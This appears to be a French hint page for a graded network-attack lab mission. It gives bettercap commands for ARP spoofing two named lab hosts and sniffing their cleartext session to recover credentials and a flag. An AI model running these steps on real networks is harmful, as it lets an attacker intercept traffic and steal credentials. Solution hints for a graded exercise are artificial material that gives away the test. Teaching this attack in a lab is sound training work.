# Aide — Mission 3 : Attaque réseau

*Consulter cette page retire 0.5 point sur la note finale.*

Sur un réseau local commuté (switché), le trafic d'une autre machine ne
vous arrive normalement pas — sauf si vous détournez ce trafic vers vous.

**Technique attendue :** une attaque de type **ARP spoofing** (usurpation
de la table ARP d'une ou des deux machines pour vous placer en position
d'intercepteur), suivie d'une capture/analyse du trafic intercepté entre
`10.13.0.20` et `10.13.0.21`, réalisée avec **bettercap**.

## Utiliser bettercap

1. **Identifier votre interface réseau** (celle sur le même segment que
   `10.13.0.20`/`10.13.0.21`) :
   ```
   ip a
   ```
   Repérez le nom de l'interface (`eth0`, `br-xxxx`, …).

2. **Lancer bettercap sur cette interface** :
   ```
   sudo bettercap -iface <votre_interface>
   ```
   Vous arrivez dans la console interactive de bettercap (`» `).

3. **Vérifier que les deux machines sont visibles** :
   ```
   net.probe on
   net.show
   ```
   Vous devez voir `10.13.0.20` et `10.13.0.21` dans la liste.

4. **Cibler précisément les deux machines pour le spoofing** (évite de
   perturber tout le réseau) :
   ```
   set arp.spoof.targets 10.13.0.20,10.13.0.21
   set arp.spoof.fullduplex true
   ```

5. **Démarrer le spoofing ARP** :
   ```
   arp.spoof on
   ```
   À partir de là, le trafic entre les deux machines transite par vous.

6. **Démarrer le sniffing pour voir le contenu du trafic intercepté** :
   ```
   set net.sniff.verbose true
   net.sniff on
   ```
   Laissez tourner 20 à 30 secondes : `novacorp-client` (10.13.0.21) se
   reconnecte périodiquement à `novacorp-infra` (10.13.0.20) — c'est cette
   connexion qu'il faut intercepter.

7. **Arrêter proprement** une fois les identifiants/le flag récupérés :
   ```
   net.sniff off
   arp.spoof off
   ```
   (`Ctrl+C` puis `quit` pour sortir de bettercap.)

**Piste :** vérifiez quel protocole est utilisé pour cette communication —
un protocole non chiffré transmettra tout en clair, identifiants compris,
et le flag s'y trouve directement dans la suite de la session interceptée.

**Si vous ne voyez rien passer :** vérifiez que `arp.spoof.targets`
contient bien les deux adresses (pas seulement une, sinon vous ne verrez
le trafic que dans un sens), et que `net.sniff.verbose` est activé pour
afficher le contenu des paquets et pas seulement leur en-tête.
